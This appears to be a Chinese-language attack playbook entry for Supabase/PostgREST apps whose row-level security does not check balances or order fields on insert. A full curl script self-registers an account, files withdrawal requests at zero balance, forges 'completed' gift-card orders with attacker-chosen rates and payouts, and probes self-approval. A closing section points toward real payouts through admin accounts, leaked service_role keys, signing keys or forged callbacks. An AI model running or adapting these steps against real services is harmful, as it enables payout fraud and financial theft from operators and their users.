# Supabase PostgREST 业务表无余额/资格校验：伪造提现单与"已完成"卖卡单

## 适用/原理
前端 SPA 用 Supabase SDK 直连后端，业务表（wallets / withdrawal_requests / card_orders / transactions 等）对 `authenticated` 角色开放 INSERT。
常见误配：RLS 只按 `user_id = auth.uid` 隔离"读/改自己的行"，但 **INSERT 时不校验业务约束**（余额、资格、汇率、状态），也没有列级 GRANT / trigger / CHECK 去锁敏感列 → 客户端可任意提交 amount / rate / estimated_payout / status。
结果：任何注册用户（配合开放注册自助建号）都能往出款审核队列灌单，并伪造"已完成"订单。

## 前置条件
1. 已拿到 Supabase project URL + publishable/anon key（前端 chunk 硬编码，见「Next.js 硬编码 Supabase key」条目）。
2. GoTrue 开放注册且 mailer_autoconfirm=true，自助 signup 能拿到 `access_token`（authenticated 会话）。
3. `/rest/v1/` 能列出表（或从 chunk/源码猜出表名）。

## 步骤（以通用占位，替换 PROJ / KEY / TOK / UID）

```bash
PROJ="https://<proj>.target92.example.com"; KEY="sb_publishable_xxx"
# 0) 自助注册取会话
EMAIL="test$(date +%s)@target91.example.com"
TOK=$(curl -s -X POST "$PROJ/auth/v1/signup" -H "apikey: $KEY" -H 'Content-Type: application/json' \
 -d "{\"email\":\"$EMAIL\",\"password\":\"Strong!Pass1\"}" | jq -r .access_token)
UID=$(curl -s "$PROJ/auth/v1/user" -H "apikey: $KEY" -H "Authorization: Bearer $TOK" | jq -r .id)

# 1) 兜底/证明余额为 0
curl -s "$PROJ/rest/v1/wallets?select=*" -H "apikey: $KEY" -H "Authorization: Bearer $TOK"

# 2) 余额 0 直接建提现单（关键判据：服务端不校验余额）
curl -s -X POST "$PROJ/rest/v1/withdrawal_requests?select=*" \
 -H "apikey: $KEY" -H "Authorization: Bearer $TOK" \
 -H 'Content-Type: application/json' -H 'Prefer: return=representation' \
 -d "{\"user_id\":\"$UID\",\"amount\":10,\"method\":\"paypal\",\"account_info\":\"$testpay\"}"
# 200/201 + status=pending → 可向出款队列灌单

# 3) 客户端控制 status/rate/estimated_payout 造"已完成"卖卡单
curl -s -X POST "$PROJ/rest/v1/card_orders?select=*" \
 -H "apikey: $KEY" -H "Authorization: Bearer $TOK" \
 -H 'Content-Type: application/json' -H 'Prefer: return=representation' \
 -d "{\"card_type\":\"Amazon\",\"card_name\":\"Amazon Gift Card\",\"face_value\":100,\"card_code\":\"AAAA1111\",\"rate\":0.93,\"estimated_payout\":93,\"status\":\"completed\",\"user_id\":\"$UID\"}"
# 201 回显 status=completed, rate=0.93, estimated_payout=93 → 敏感字段未锁

# 4) 试探能否自己推进状态（多数情况会被 RLS 静默拦截）
curl -s -X PATCH "$PROJ/rest/v1/withdrawal_requests?id=eq.<单号>$select=*" \
 -H "apikey: $KEY" -H "Authorization: Bearer $TOK" \
 -H 'Content-Type: application/json' -H 'Prefer: return=representation' \
 -d '{"status":"approved"}'
# 200 [] = 0 行 → RLS 拦住，状态机不在普通用户手里
```

## 判据（成立条件）
- POST withdrawal_requests 在 `wallets.available_balance=0` 时仍返回 201 + `status=pending` ⇒ 服务端不校验余额/资格（成立）。
- POST card_orders 提交 `status` / `rate` / `estimated_payout` 后原样回显（未被服务端覆盖/忽略）⇒ 敏感字段客户端可控（成立）。
- PATCH 自己单子返回 `200 []` 且 budget/transactions 不变 ⇒ 打款状态机不在普通用户权限内 ⇒ **资金未实际到账**，不要写成成功。

## 证伪 / 常见失败原因
- INSERT 被 `42501 insufficient privilege` / RLS 直接拒 → 表未对 authenticated 开放写，此路不通（转找 service_role key 泄漏、BFF 接口或管理员凭据）。
- INSERT 成功但服务端用 trigger/CHECK 强制 `status='pending'`、忽略 body 里的 rate/payout → 只是能建单，不能伪造金额/状态，降级。
- INSERT 要求余额 >= amount（DB 约束）→ 无法 0 余额灌单。
- PATCH 返回实际影响 >0 行且 status 变更落地 → 能自审自批，危害升级到可直接出款，需立即核实是否产生 transactions / 真实打款。
- 别把"接口 201/200 回显 success"当资金到账：以 wallets 入账 / transactions 记录 / 通道侧实际打款为准。

## 后续（若要真打到发货）
本层只能灌出款审核队列，真正下发需：管理员账号 / service_role key / 通道签名密钥 / 回调伪造。拿到其中任一，再看 withdrawal_requests 的审核→paid 状态机与 transactions 落账。